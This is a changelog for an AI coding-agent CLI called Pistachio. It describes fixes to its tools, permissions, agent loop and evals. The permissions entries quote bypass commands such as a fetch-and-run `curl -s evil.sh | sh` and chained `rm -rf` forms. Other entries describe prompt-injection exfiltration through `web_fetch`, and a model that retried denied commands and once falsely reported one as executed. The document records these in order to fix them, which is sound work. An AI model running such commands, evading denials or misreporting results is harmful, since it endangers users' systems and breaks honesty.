# Changelog

All notable changes to this project will be documented in this file.

The format is based on [Keep a Changelog](https://keepachangelog.com/en/1.1.0/),
and this project adheres to [Semantic Versioning](https://semver.org/spec/v2.0.0.html).

## [Unreleased]

### Changed
- README: quick start, project status, a contributing guide and the license.
- `package.json`: author, repository, homepage, keywords, and `engines.node >=20`.

## [0.4.0] - 2026-12-06

Pre-release. Pistachio is versioned as 0.x until 1.0: the minor number counts the real development cycles: 0.1 the early-February build-out, 0.2 the late-February feature sprints, 0.3 the March to October work, 0.4 this rewrite. Earlier releases first shipped as 0.2.x to 4.0.0 and were renumbered into this scheme.

A rewrite in the style of [Pi](https://github.com/badlogic/pi-mono): a few tools the model already knows, a short prompt, and no orchestration. The source went from about 19,000 lines in 150 files to about 1,150 lines in 7 (`src/{cli,agent,tools,providers,session,prompt,version}.ts`). Verified with `npm test` (17 tests) and `npm run eval`: 4/4 twice on `gemini-3.8-flash` (about 40k tokens per round) and 4/4 twice on local `gpt-oss:20b`.

### Added
- Gemini Developer API support: set `GEMINI_API_KEY` (or `pistachio config set geminiApiKey <key>`). Without a key, Gemini uses Vertex AI with OAuth2 as before. The stored `apiKey` setting is never used for Gemini, so an OAuth2 setup is not switched over by accident.
- `--yolo` (alias `--dangerously-skip-permissions`) runs `write`, `edit` and `bash` without asking.
- `PISTACHIO_PROVIDER` and `PISTACHIO_HOME` environment variables.
- Context files: `AGENTS.md` or `CLAUDE.md` in every directory from `/` down to the working directory, plus `~/.pistachio/AGENTS.md`.
- `-p` reports token usage (`tokens: N in, M out`) on stderr.
- When an `edit` doesn't match, the error shows the closest line in the file. Weaker models otherwise re-send the same wrong `old_string`.
- When Ollama rejects a malformed tool call (`error parsing tool call`), the model is told and retries instead of the turn ending.
- `pistachio config unset <key>`.
- A landing page in `docs/index.html`, ready for GitHub Pages: light pistachio colours, works on phones.

### Changed
- **Breaking:** four tools, `read`, `write`, `edit` and `bash`, replace 18. Search, git, directory listing and web access go through `bash`. The `edit` parameters are `path`, `old_string` and `new_string`. The `bash` `timeout` is in milliseconds (default 120000, max 600000).
- **Breaking:** the command line is `pistachio` (interactive) or `pistachio -p "<prompt>"` (one-shot, also reads piped stdin). `chat` is still accepted as a no-op word. The old subcommands and flags are gone (see Removed).
- **Breaking:** approvals. `write`, `edit` and `bash` ask yes / no / always. "Always" for `bash` covers only that exact command; for `write` and `edit` it covers all file changes for the session. In `-p` mode without `--yolo` these tools are denied. Approval rules in `.agent/permissions.json` are no longer read.
- **Breaking:** sessions are JSONL files in `~/.pistachio/sessions/<directory>/`, one message per line, saved after every step. `-c` continues the latest one for the directory. Earlier sessions are not migrated.
- The interface is a plain readline prompt with streamed output in place of the Ink UI. Calls to `write`, `edit` and `bash` are shown (the command, or the diff) right before their approval question. End a line with `\` to continue it. The commands are `/new`, `/compact` and `/exit`.
- The system prompt is about 20 lines.
- Compaction summarizes everything except the last few messages once the estimated context passes 80% of the window. It never separates a tool result from its call. The estimate is the last reported usage plus what was added since, so a large tool result counts before the next request.
- Gemini's default model is `gemini-3.8-flash`, Ollama's is `qwen3-coder:30b`, and Claude's is `claude-sonnet-4-6`.
- Vertex AI OAuth2 tokens come from a small fetch-based cache instead of the google-auth-library client.
- Settings stay in the same config file (Conf `pistachio`), so existing settings keep working.
- Evals run each task's project alone in its own folder, with the session store next to it, and pass `--yolo` instead of writing a permissions file.

### Removed
- **Breaking:** subagents (`task_agent`), MCP servers, LSP tools, hooks, skills, custom slash commands, agent profiles and plan mode, worktrees (`--worktree`), snapshots, the todo, memory, web fetch, web search and clarification tools, images and vision, the OS sandbox and bash parser, the model registry, cost tracking and `maxSessionCost`, `effortLevel`, `autoMemory`, `streaming: false` (blocking mode), `--output-format`, and the debug log in `.agent/logs/`.
- The `mock` provider.
- Dependencies: `ink`, `react`, `@inkjs/ui`, `commander`, `winston`, `marked`, `marked-terminal`, `js-tiktoken`, `diff`, `figures`, `ignore`, `google-auth-library`, and the dev dependencies `ink-testing-library`, `ts-node`, `@types/react`, `@types/diff` and `@types/marked-terminal`.
- `smoke-test.mjs`, `test-ollama.mjs`, `fix-agent.mjs` and `fix-llm-stream.mjs`.

### Fixed
- After Ctrl+C, the next turn no longer picks the cancelled request up again: the history records `[Cancelled by the user]`.
- Ctrl+C while an approval question is open cancels the question. The next input is no longer taken as its answer.
- `web_fetch` no longer follows redirects to other hosts (the tool is gone).
- Evals no longer pass by accident. A model that searched `..` found an earlier run's "All tests now pass" in a sibling folder and repeated it.

### Security
- Without `--yolo`, every `bash` command is asked unless "always" was chosen for that exact command. There are no allow or deny pattern rules any more. With `--yolo` nothing is asked: use it only in a disposable directory or a container.

## [0.3.9] - 2026-10-01

Core loop correctness and tool diet.

Fixes from the 2026-09-30 audit ("how does Pistachio become a second Claude Code?"). Each bug
was reproduced by running the compiled code before the change and re-checked after it.
Theme: the harness must hand the model faithful tool results and never corrupt or replay work.
The last part halves the tool list and fixes what the evals showed local models tripping on.

### Fixed
- **Reads returned a stub instead of the file.** Since f034241 (v0.3.7) every `read_file`,
  `read_file_window`, `find_files` and `list_directory` result over 500 chars was replaced by
  `[Summary: Read file — N lines … Use read_file again to see full content.]`, so models invented
  file contents. Tools now return the real output; only the existing head/tail truncation above
  ~20k chars applies. (`src/tools/adapter/output.ts`, `src/tools/adapter/index.ts`)
- **Edits wrote the wrong text or the wrong place** (`applyEdits`, `src/core/file-utils.ts`):
  - `$&`, `$$` and `$'` in `new_string` were interpreted by `String.replace` (`'\\$&'` was written
    as `'\\foo(bar);'`). Replacement text is now inserted literally.
  - An `old_string` matching several places silently edited the first. It now fails and asks for
    more context.
  - A Levenshtein ≥85% fallback overwrote near-miss blocks (it reverted `timeoutMs: 60_000` to a
    stale `30_000`). Removed: matching is exact, or whitespace-insensitive, and must be unique.
- **Same `$` corruption elsewhere:** `@file`/`@url` mentions (file content sent to the model was
  altered), `@import` in instruction files, `$ARGUMENTS` in custom commands, the system prompt
  template (agent `.md` bodies) and prompt-hook templates now use function replacers.
- **Parallel edits lost updates.** The AI SDK runs a step's tool calls concurrently; two
  `edit_file` calls on one file both reported success and one edit vanished. Non-`isSafe` tools now
  execute one at a time (approval prompts still batch). (`src/tools/adapter/index.ts`)
- **A transient error re-ran the whole turn.** `withRetry` wrapped the entire multi-step
  `generateText` call, so an error at step N re-executed every earlier tool call (3× observed).
  Removed; the AI SDK already retries each request. (`src/core/llm-stream.ts`)
- **Streaming swallowed API errors.** Error parts in `fullStream` were ignored: the turn ended
  silently and the SDK printed a stack trace over the Ink UI. Errors are now reported after the
  steps that already ran are saved to history. (`src/core/llm-stream.ts`, `src/core/agent.ts`)
- **Shell output was rewritten by guesswork.** `output-parser.ts` turned `grep -n vitest
  package.json` into "✔ Tests passed", `which tsc` into "✔ Type check passed" and dropped file
  paths from ESLint output. Deleted; `run_shell_command` returns raw stdout/stderr and exit code.
- **Cancel did not cancel.** Ctrl+C×2 only reset UI state while the request and tools kept running,
  and the input box could start a second concurrent turn on the same history.
- **Timed-out shell commands left their children running.** Commands now run in their own process
  group, which is killed on timeout or cancel. (`src/tools/shell-session.ts`)
- **Subagent timeouts did not stop the subagent**, they only stopped waiting for it.
- **Test mocks emitted invalid streams** (`text-delta` without `text-start`); the swallowed errors
  had hidden it. Fixed in the mocks and in the `mock` provider.
- **Status messages never rendered.** `system` items were built with `content` but rendered from
  `text`, so "Copied …", "Memory cleared", "No uncommitted changes" (`/copy`, `/memory`, `/diff`)
  and similar notices printed nothing.
- **Repeated compaction duplicated the summary.** With a summary already present and nothing new
  to summarize, `compact()` prepended the summary stub again.
- **"submits on Enter" test was skipped as untestable.** It wrote `'hello\r'` in one chunk, which
  Ink treats as a paste; sending Enter separately works, and the test is enabled.
- **Provider IDs never matched.** The AI SDK reports `anthropic.messages`, `openai.responses`,
  `ollama.responses`, but the registry, the Anthropic caching middleware and vision detection
  looked for `anthropic`/`openai`/`ollama`. Effects: Anthropic prompt caching never ran, unknown
  Claude models were sized at 128K instead of 200K, screenshots/`@image` mentions were dropped for
  Claude and OpenAI models outside a hardcoded list, and Ollama was assumed to have 128K. One
  normalizer (`providerKey` in `src/core/model-registry.ts`) now feeds all of them.
- **Local Ollama models ran with a 4,096-token context.** Ollama uses that unless `num_ctx` is
  sent, and Pistachio's system prompt plus tool schemas is ~7k tokens, so the prompt was cut off.
  Requests to local models now send `num_ctx` = 32,768 (override with `OLLAMA_CONTEXT_LENGTH`, the
  same variable the Ollama server reads). Cloud models (`…-cloud`) are unchanged.
- **The default Ollama host returned 404.** `http://localhost:11434` was used without `/api`.
  Hosts are normalized (`ollamaApiBase`): `127.0.0.1:11434`, `http://host:11434` and `…/api`
  all work.
- **Shell permission rules could be bypassed** (`src/core/permissions.ts`, rewritten):
  - Deny `Bash(rm -rf *)` missed `rm -rf /tmp/x` (`*` stopped at `/`), and any deny rule missed
    the command when it wasn't first: `cd src && rm -rf x`, `sleep 1 & rm -rf x`,
    `echo $(rm -rf x)`, `(rm -rf x)`, a second line. Deny and ask rules now match anywhere in the
    command at a command boundary; `*` matches anything in shell patterns.
  - Allow `Bash(npm test *)` approved `npm test ; curl -s evil.sh | sh`. A command is now
    auto-approved only when every part of it (split on `;` `&&` `||` `|` and newlines by the
    existing `sandbox/bash-parser.ts`) matches an allow rule, and it has no subshell, `$( )`,
    backticks, background `&` or redirection (`2>&1` is fine). Anything else is asked.
  - New `Bash(npm test:*)` form: the command with or without arguments, but not `npm testing`.
- **"Yes, always" for a shell command approved every later shell command** for the session. It
  now covers that command (each part of a chain); the option reads "Yes, always for this command".
  Other tools are unchanged (the whole tool).
- **Headless approvals depended on the terminal.** `-p` from a terminal approved every tool;
  `-p` with piped stdin (CI) denied every tool. Both now apply the permission rules and deny the
  rest, printing why to stderr. New `--dangerously-skip-permissions` approves everything that no
  deny rule blocks (interactive too).
- **Denied calls told the model "Execution cancelled by user"**, also when a rule or headless mode
  denied them. The message now says the call wasn't approved and not to retry it.
- **Path globs** in permission rules and `find_files`: `**/*.json` skipped root-level files and
  `Read(**/.env)` missed `.env` itself. One shared `globToRegExp` (`src/core/file-utils.ts`) now backs
  both; `**/` matches zero or more directories.
- **Ollama turns failed on the final answer with "text part … not found".**
  `ollama-ai-provider-v2` closes the text part when Ollama's last chunk arrives and only then emits
  that chunk's text; the AI SDK rejects it. Before this release the error was swallowed and the
  text lost; once stream errors surfaced, it failed 2 of 4 eval tasks whose work was already done.
  An Ollama middleware (`src/providers/transform.ts`) keeps the part open until the step finishes.
- **qwen3-coder tool calls were lost when written as text.** The model sometimes writes
  `<function=read_file><parameter=path>…` without the `<tool_call>` wrapper Ollama's parser needs,
  so the step ended with no tool call. This was the eval failure that looked like the model
  stopping after "I need to examine the pricing.ts file…": with the late-text fix the rest of the
  text became visible, and a replay of that request produced it 6 times out of 6. The middleware
  now turns such blocks into real calls when a step has none (streaming and blocking), only for
  tools that exist.
- **Arguments sent as JSON strings.** qwen3-coder sent `edit_file`'s `edits` as a string (with raw
  newlines inside, which is invalid JSON) on every attempt in a run, and `edit_file` crashed with
  "Cannot read properties of undefined (reading 'split')" until the model rewrote the file with
  `write_file`. Non-string arguments that arrive as strings are now parsed back, tolerating raw
  newlines/tabs (`repairArgs` in `src/tools/adapter/index.ts`), and a malformed `edits` gets an
  error that shows the expected shape.
- **`web_fetch` never asked.** It ran without approval, so a prompt-injected page could have the
  model fetch a URL carrying workspace data to any host. It now asks, and "Yes, always for this
  domain" covers that host only (an unparsable URL adds nothing). `Fetch(https://docs.x.dev/**)`
  rules still approve in advance; headless runs need such a rule or the skip flag.
- **`-c`/`--continue` resumed nothing.** It asked for the latest session after creating the new
  one, got the new, empty session back and skipped it; and it searched every project. Now it
  takes the latest other session of the current directory (sessions record their directory) and
  copies that history into the new session, so `-c` again later continues the same conversation.
  Checked with the mock provider: no resume from another project, a resume in the same one, and
  4 messages after two `-c` runs. Sessions saved before this release have no directory and are
  not picked by `-c`.
- **`--provider` was ignored by startup checks.** Config validation and onboarding read the stored
  provider: `pistachio --provider ollama` on a fresh install opened the provider picker and headless
  runs printed "Config error [geminiOAuth2]". Both now check the provider the run uses.
- **Rebuilding didn't update profiles or templates.** `npm run build` copied them into
  `dist/core/profiles/profiles` once `dist/core/profiles` existed, so edited profiles and the edited
  system prompt never reached `dist/`.

### Changed — Pistachio runs its own agent loop
`AgentCoreV2.runTurn()` now drives the turn one step at a time: each step is a single model
request plus the tools it calls (`LLMStream.generate`/`stream` no longer run the AI SDK's
multi-step loop). `chat()` and `streamChat()` are thin wrappers over the same loop, replacing two
~150-line copies. Between steps the agent:
- saves the step to history and the session transcript (a crash or error no longer loses the
  steps that already ran their tools);
- checks the context window and compacts if it reached 90% (previously only checked when a turn
  started, so a long turn could overflow mid-way);
- hands over text the user typed while the turn was running (see Added);
- stops on cancel, on the step cap, or when the same tool calls keep returning the same output.

It continues while a step ran tools, like the SDK's own loop, rather than trusting
`finishReason`: Ollama reports `stop` for steps that called tools (the eval caught this).

Related changes:
- **Step cap raised and made a pause, not a wall.** Default 25 → 100 (explore/general/plan
  subagents 10–15 → 50); a stored 25 is migrated to 100 (config `projectVersion` 0.2.1). At the cap
  the user sees the step summary and can continue; the injected "STOP making tool calls… ask the
  user for guidance" message is gone (it contradicted choosing "continue").
- A turn stopped early returns its text so far, or why it stopped, instead of
  `"I'm not sure how to respond to that."` (a subagent at its cap used to hand that to its parent).
- **Streaming is the default** for new configs (`streaming: true`). Existing configs keep their
  stored value. Blocking mode uses the same loop and shows each step's text as it completes; the
  fake typewriter effect is gone, and the final message is markdown-rendered in both modes.
- **Context usage is cached per message.** `getTokenUsagePct()` re-tokenized the whole history on
  every call (~240 ms at ~500 KB) and is called on every UI render and now before every step.
- Screenshots/`@image` attachments work in streaming mode too (they were only sent by the blocking
  path), and images buffered after the first one are no longer lost (the buffer array was replaced
  instead of cleared, orphaning the reference tools write to).

### Changed — 18 tools instead of 36
The tool schemas sent with every request went from 36 tools (18.8k chars, ~4.7k tokens) to 18
(11.1k chars, ~2.8k tokens); on a local model with a 32k window that is 6% of the context back.
What replaces each removed tool:
- `read_file_window`, `get_file_info` → `read_file` takes `offset`/`limit`. A file too large for
  one call comes back in pages that end with `[Lines 1–480 of 2000. Continue with offset=481.]`;
  before, output truncation silently cut the middle out of large files.
- `git_status`, `git_diff`, `git_log`, `git_show`, `git_commit`, `git_stash` → `run_shell_command`.
  `git status|diff|log|show`, `ls`, `pwd` and `cd` now run without asking (deny and ask rules still
  apply; `--output` and `--no-index` are excluded since they write or read arbitrary files).
  The old `git_show` ran `git show --stat`, so the model never saw what a commit changed: asked
  which function the last commit changed, it answered with the file name.
- `move_file`, `delete_file`, `create_directory`, `diff_files` → the shell (`mv`, `rm`, `mkdir -p`,
  `diff -u`), which asks as these did; `write_file` already creates parent directories. `/undo`
  now covers `write_file` and `edit_file` only.
- `multi_edit` → one `edit_file` per file (it was also missing from `/undo`).
- `todo_read` → every `todo_write` call returns the list. `memory_read` → `.agent/memory.md` is
  already in the system prompt; topic files are read with `read_file`.
- `think` (a no-op that cost a model round-trip) and `enter_worktree`/`exit_worktree` (the `-w`
  flag stays).

Related changes:
- Explore subagents and plan mode have no shell, so they lost git access; the branch, status and
  last 5 commits (as of session start) are in the system prompt. Their profiles listed tools that
  never existed (`get_symbol_definition`, `find_references`, `plan_enter`/`plan_exit`/
  `plan_advance`); these are now `lsp_*`, and the plan prompt no longer tells the model to call
  `plan_advance`/`plan_exit`.
- Permission aliases `Delete`, `Move`, `Diff` and `Git` went with their tools. A rule like `Git`
  (which meant `git_commit`) is now written `Bash(git commit:*)`.
- `/commit` asks the model for `git status`/`git diff`/`git commit` through the shell.
- `edit_file` takes one change as `old_string`/`new_string` (like Claude Code's Edit), with `edits`
  only for several. qwen3-coder wrote the old array-only form as multi-line JSON inside its XML tool
  call, and Ollama's parser rejected it ("element <parameter> closed by </function>") in all 5
  fix-the-bug runs. The description no longer points to a `patch_file` tool that doesn't exist,
  and `line_hint` left the schema (read output has no line numbers to take it from).

### Changed — system prompt
- New `## Environment` section: working directory, platform and date (the model knew none of them).
- Skills are listed by name and description; `invoke_skill` returns a skill's instructions when it
  is used. Every skill's full instructions used to be inlined into every request.
- Tool guidance names `run_shell_command` for git, moving/deleting files, builds and tests.
- `AGENTS.md` and `CLAUDE.md` at the project root are read along with `PISTACHIO.md`, so repos
  set up for other agents work without a copy.

### Added
- **Type while the agent works.** Text entered during a turn is queued and given to the model before
  its next step (or right after its answer); slash and `!` commands stay as a draft until the turn
  ends.
- `AgentCoreV2.abort()`: cancels the in-flight request; tools receive an `abortSignal`
  (shell kills the process group, subagents stop).
- Esc (when no completion menu is open) and Ctrl+C×2 interrupt a running turn; "Interrupted." is
  shown. Enter during a run keeps the draft instead of starting a second turn.
- `--dangerously-skip-permissions` and the `Bash(cmd:*)` rule form (see Fixed).
- `npm run eval` (`evals/run.mjs`): scripted tasks through the real CLI (`pistachio -p`) in
  throwaway directories. `PISTACHIO_CLI=…` compares builds; extra args go to the CLI (e.g.
  `--provider ollama`).
- Tests: tool results are not stubbed; mutating tools are serialized; edit uniqueness and `$`
  handling; no replay on a failed step; stream error/abort handling; `agent.abort()`; subagent
  cancellation; shell timeout/abort kill the process tree.

### Removed
- `summarizeToolResult`, the Levenshtein edit tier and the `editSimilarityThreshold` config key.
- `withRetry`, `isRetryable`, the rate-limit fallback model and the `fallbackModel` config key.
  (The fallback was unreachable: real 429s arrive as `AI_RetryError` without a status code.)
- `src/tools/output-parser.ts` and its tests.
- The Ctrl+B "move to background" binding (it hid a turn that kept running).
- 18 tools (see "18 tools instead of 36") with their modules and tests: `src/tools/git.ts`,
  `think.ts`, `multi-edit.ts`, `worktree.ts`, and six classes in `file-system.ts`.
- `src/tools/ai-sdk-adapter.ts` (467 lines): an older copy of `src/tools/adapter/` that nothing
  ran; its test file tested the copy. The two types still imported from it live in
  `adapter/middleware.ts`.
- `PromptBuilder.buildSplitPrompt` (unused) and the category table in `src/tools/tool-filter.ts`
  (plan mode now lists its tools by name).

### Changed
- Running-phase status bar hint now lists real keys: `esc interrupt · T thinking · ctrl+p pause`.
- Anthropic prompt caching (the existing middleware in `src/providers/transform.ts`) is now
  actually applied to Claude requests. Not yet verified against the live API.
- The dormant `temperature: 1` (Anthropic) and `0.7` (Ollama) overrides were removed rather than
  switched on by the provider-ID fix; those models keep their own defaults. Gemini's existing
  `0.8` is unchanged.

### Verification
- `tsc` clean; 977 unit tests pass (run twice); CLI e2e tests pass; no new lint errors.
- Audit probes re-run against the new build: reads return content, `$&` stays literal, ambiguous
  and near-miss edits are refused, a failed step 2 no longer re-runs step 1's tool, stream errors
  surface with completed steps kept, both parallel edits land, timed-out commands leave nothing.
- Eval `answers a question that needs a file longer than 500 chars`:
  - pre-fix build, `ornith:latest` (9B, local): FAIL with an invented answer ("the file contains
    a `Pricing` class with `calculatePrice`, `applyDiscount`…" — none of which exists);
  - after the read fix only: FAIL — `ollama ps` showed a 4,096 context and the model lost the
    question ("Got it. Ready for your request.");
  - after the Ollama fix, `ornith:latest`: reads the file, answers 17 (wrong arithmetic; the
    model's limit, not the harness's);
  - after the Ollama fix, `qwen3-coder:30b` (local): PASS.
  - after the agent-loop change: FAIL (`finishReason` 'stop' with tool calls ended the turn after
    step 1), fixed, then PASS 4/4 in streaming mode. In blocking mode it passed 2/4: this model
    sometimes writes its tool call as text that Ollama's non-streaming parser doesn't pick up.
- UI (`src/ui/__tests__/App.running.test.tsx`): text typed mid-turn is queued and no second turn
  starts, commands stay as drafts, Esc closes an open menu and then interrupts, "Interrupted." shows.
- Permissions: 1003 unit tests pass (run twice), 24 of them new in
  `src/core/__tests__/permissions.test.ts` (each bypass above, `:*`, session scope, root-level
  globs). Headless runs with `qwen3-coder:30b`, asked to run `touch made-by-agent.txt`:
  - no rule: every shell call denied, no file;
  - `--dangerously-skip-permissions`: file created;
  - allow `Bash(touch:*)`: `touch` ran; `ls -l`, `cat`, `rm` and `touch … && echo "DONE"` were
    denied;
  - deny `Bash(touch *)` plus the flag: `touch` denied, the other commands ran.
- Eval after the permission changes: 4/6 PASS. Both failures ended at step 1 with "I need to
  examine the pricing.ts file…" and no tool call; no permission check was involved (later traced
  to the text-written tool calls fixed above).
- Tool diet: 917 unit tests pass (the deleted tools took their tests with them); `tsc` clean;
  CLI e2e tests pass with `HOME` redirected; no new lint errors in touched files.
- Evals grew to 4 tasks (`evals/run.mjs`): the file question, fix a bug until `npm test` passes,
  name the function the last commit changed, rename a function across 3 files. Each runs headless
  in a temp dir with the permissions a user would grant (`Edit`, `Write`, `Bash(npm test:*)`,
  `Bash(node --test:*)`). Checked against a do-nothing CLI (0/4) and a scripted solver (4/4).
  Results with local `qwen3-coder:30b`, builds made from this tree (one round = the 4 tasks):

  | Build | Rounds | Passed | Notes |
  |---|---|---|---|
  | Before the late-text fix | 1 | 1/4 | 2 runs did the work, then exited with "text part … not found" |
  | A: 36 tools + late-text fix | 2 | 4/8 | `git_show` showed only `--stat`: 1/2 on git history |
  | B: 18 tools | 2 | 4/8 | git history 2/2 via `git show`; no task got worse |
  | C: B + prompt changes | 1 | 2/4 | |
  | D: C + text tool calls + argument repair | 1 | 2/4 | file question: call recovered, answered 13 (model arithmetic) |
  | E: D + flat `edit_file` | 1 run | 1/1 | fix-the-bug, 0/5 in all earlier builds; the edit applied first try |

  Fix-the-bug failed in A–D the same way every time: Ollama could not parse the `edits` array call
  (see the `edit_file` change). Rename passed in every build. These are small samples on one local
  model: they show where the harness broke, not a pass rate. A round took 15–20 minutes on this
  machine (the model runs 18% on CPU at a 32k context); a second E run was cut off and the
  remaining planned rounds were stopped.

### Known issues found here (not fixed in this entry)
- With `qwen3-coder` on Ollama, blocking mode (`streaming: false`) lost tool calls about half the
  time. Most likely the text-written calls that streaming also had; their recovery covers blocking
  mode in unit tests but was not re-measured against the live model. Stored configs keep
  `streaming: false` until changed.
- `web_fetch` follows redirects to other hosts without asking (an approved host can bounce the
  request elsewhere). Claude Code reports cross-host redirects instead of following them.
- After a denial, `qwen3-coder:30b` retries the same or similar commands (4–7 shell calls per run)
  or switches to `write_file`; in one run it reported the denied command as executed.
- A tool call recovered from text still shows its raw `<function=…>` markup in the transcript.
- When Ollama fails mid-stream it sends `{"error": …}`, which `ollama-ai-provider-v2` (also 3.6.0
  and 4.0.1) drops with a console warning (printed over the TUI), so the step just ends. Seen 5
  times, each on qwen3-coder's array-form `edit_file` call ("qwen tool call parsing failed" in
  Ollama's server log), which the flat form avoids; any other mid-stream error still ends silently.
- Pruning targets the full context window while the pre-call guard reserves room for output, so a
  history pruned to "fit" can still be rejected by the guard.
- Gemini still gets `temperature: 0.8`; Google recommends the default 1.0 for Gemini 3 models.
- The Anthropic cache breakpoint sits on the second-to-last user message, so tool steps within a
  turn are never cached.
- `categorizeError` (`src/core/errors.ts`) and `src/providers/ai-sdk/gemini-errors.ts` are now unused.

## [0.3.8] - 2026-09-20

The "Ponytail" architectural refactor (commits 8267c4d to a395b49; the package version stayed 0.3.8).

### Removed (Executed in PR #16)
- **Circuit Breaker (`circuit-breaker.ts`)**: Removed the microservice-style closed/half-open/open state machine in favor of standard AI SDK retries and fast failures.
- **Doom Loop Detector (`doom-loop-detector.ts`)**: Removed brittle custom fuzzy-string matching and manual turn tracking. Replaced with native AI SDK `maxSteps` and LLM context awareness.
- **Config Pipeline (`config-pipeline.ts`)**: Removed 160 lines of static classes used to merge LLM configuration. Replaced with native JavaScript object spreading.

### Changed & Removed (Approved Planned Fixes)
- **Prompt Builder (`prompt-builder.ts`)**: Extracting hardcoded TypeScript string concatenations into standard `.md` template files to separate configuration from engine code.
- **Agent Profiles (`agent-profiles.ts`)**: Moving `BUILD_PROFILE`, `PLAN_PROFILE`, and `EXPLORE_PROFILE` from hardcoded TypeScript constants into dynamic JSON/Markdown configurations.
- **Session Store (`session-store.ts`)**: Replacing the 500-line raw SQLite (`better-sqlite3`) implementation with a simple, lightweight JSON Lines (`.jsonl`) append-only transcript format.
- **Context Manager (`context-manager.ts`)**: Deprecating custom `.gitignore` parsing and manual repo mapping in favor of standard CLI tools (e.g., `fd` or `tree`) and lightweight `fs` utilities.
- **Agent Orchestration**: Removing rigidly enforced "Assess -> Route -> Plan -> Implement" state machines to allow the AI SDK's native ReAct loop to operate more efficiently without artificial constraints.

[Unreleased]: https://github.com/mhashem/pistachio/compare/v0.4.0...HEAD
[0.4.0]: https://github.com/mhashem/pistachio/releases/tag/v0.4.0
